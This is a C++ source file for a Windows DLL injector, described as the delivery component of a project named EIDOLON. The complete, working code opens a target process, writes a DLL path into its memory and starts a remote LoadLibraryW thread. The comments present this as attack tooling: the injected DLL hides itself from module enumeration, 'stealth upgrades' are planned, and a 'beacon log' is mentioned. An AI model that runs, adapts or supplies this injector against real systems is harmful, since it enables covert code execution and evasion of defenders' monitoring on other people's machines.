// injector.cpp — EIDOLON delivery component (Windows, classic LoadLibrary).
//
// Standard CreateRemoteThread + LoadLibraryW injection into a target process.
// This is the simplest working delivery; per the analysis (README §7) it is
// also the most visible one (the DLL appears in module enumerations — which
// is why SpoofLayer filters itself from both enumeration views once loaded).
// Manual mapping / cave-based transfer are the stealth upgrades, built on the
// poc/injection_poc.cpp placement results.
//
// Usage: injector.exe <pid | process_name.exe> <path\to\SpoofLayer.dll>
// Build: cross-verified with llvm-mingw (see ../build.sh).

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string>

static DWORD find_pid(const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) };
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe))
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return pid;
}

int wmain(int argc, wchar_t** argv) {
    if (argc < 3) {
        printf("usage: injector.exe <pid | process.exe> <dll path>\n");
        return 1;
    }
    DWORD pid = wcstoul(argv[1], nullptr, 10);
    wchar_t dll[MAX_PATH];
    GetFullPathNameW(argv[2], MAX_PATH, dll, nullptr);

    if (!pid) pid = find_pid(argv[1]);
    if (!pid) { printf("[!] target process not found\n"); return 1; }
    printf("[*] target pid %lu, dll %ls\n", pid, dll);

    HANDLE h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!h) { printf("[!] OpenProcess failed (%lu)\n", GetLastError()); return 1; }

    size_t sz = (wcslen(dll)+1) * sizeof(wchar_t);
    LPVOID remote = VirtualAllocEx(h, nullptr, sz, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { printf("[!] VirtualAllocEx failed\n"); return 1; }
    if (!WriteProcessMemory(h, remote, dll, sz, nullptr)) {
        printf("[!] WriteProcessMemory failed\n"); return 1;
    }
    auto pLoad = (LPTHREAD_START_ROUTINE)GetProcAddress(
        GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
    HANDLE t = CreateRemoteThread(h, nullptr, 0, pLoad, remote, 0, nullptr);
    if (!t) { printf("[!] CreateRemoteThread failed\n"); return 1; }
    WaitForSingleObject(t, 10000);
    DWORD code = 0; GetExitCodeThread(t, &code);
    printf("[%c] remote thread exit %08lx — check the DLL beacon log\n",
           code ? '+' : '!', code);
    CloseHandle(t); VirtualFreeEx(h, remote, 0, MEM_RELEASE); CloseHandle(h);
    return 0;
}
